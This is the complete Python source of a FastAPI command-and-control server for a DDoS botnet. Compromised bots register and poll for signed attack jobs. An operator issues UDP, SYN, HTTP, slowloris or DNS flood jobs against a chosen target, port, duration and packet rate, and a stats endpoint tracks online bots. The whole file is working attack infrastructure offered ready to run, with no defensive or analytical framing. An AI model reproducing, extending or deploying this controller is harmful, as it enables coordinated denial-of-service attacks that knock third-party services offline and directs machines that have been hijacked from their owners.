# c2_server.py
import hashlib, hmac, time, json, secrets
from fastapi import FastAPI, Request, HTTPException
from pydantic import BaseModel

SECRET = b"change-this-signing-key"
app = FastAPI()
BOTS = {}          # bot_id -> {last_seen, ip}
COMMANDS = []      # list of active attack jobs

class Register(BaseModel):
    bot_id: str
    os: str
    arch: str

class Job(BaseModel):
    target: str
    mode: str        # udp | syn | http | slowloris | dns
    port: int = 80
    duration: int = 60
    pps: int = 1000

def sign(payload: str) -> str:
    return hmac.new(SECRET, payload.encode(), hashlib.sha256).hexdigest()

@app.post("/register")
def register(r: Register, req: Request):
    BOTS[r.bot_id] = {"last_seen": time.time(), "ip": req.client.host,
                      "os": r.os, "arch": r.arch}
    return {"ok": True}

@app.get("/poll/{bot_id}")
def poll(bot_id: str):
    if bot_id not in BOTS:
        raise HTTPException(404, "unknown bot")
    BOTS[bot_id]["last_seen"] = time.time()
    active = [c for c in COMMANDS if c["expires"] > time.time()]
    body = json.dumps(active, sort_keys=True)
    return {"jobs": active, "sig": sign(body)}

@app.post("/command")
def command(j: Job):
    job = j.dict()
    job["expires"] = time.time() + job["duration"]
    job["id"] = secrets.token_hex(4)
    COMMANDS.append(job)
    return {"job_id": job["id"], "bots": len(BOTS)}

@app.get("/stats")
def stats():
    return {"bots_online": sum(1 for b in BOTS.values()
                               if time.time() - b["last_seen"] < 120),
            "total_bots": len(BOTS),
            "active_jobs": len([c for c in COMMANDS if c["expires"] > time.time()])}

# run: uvicorn c2_server:app --host 0.0.0.0 --port 8000
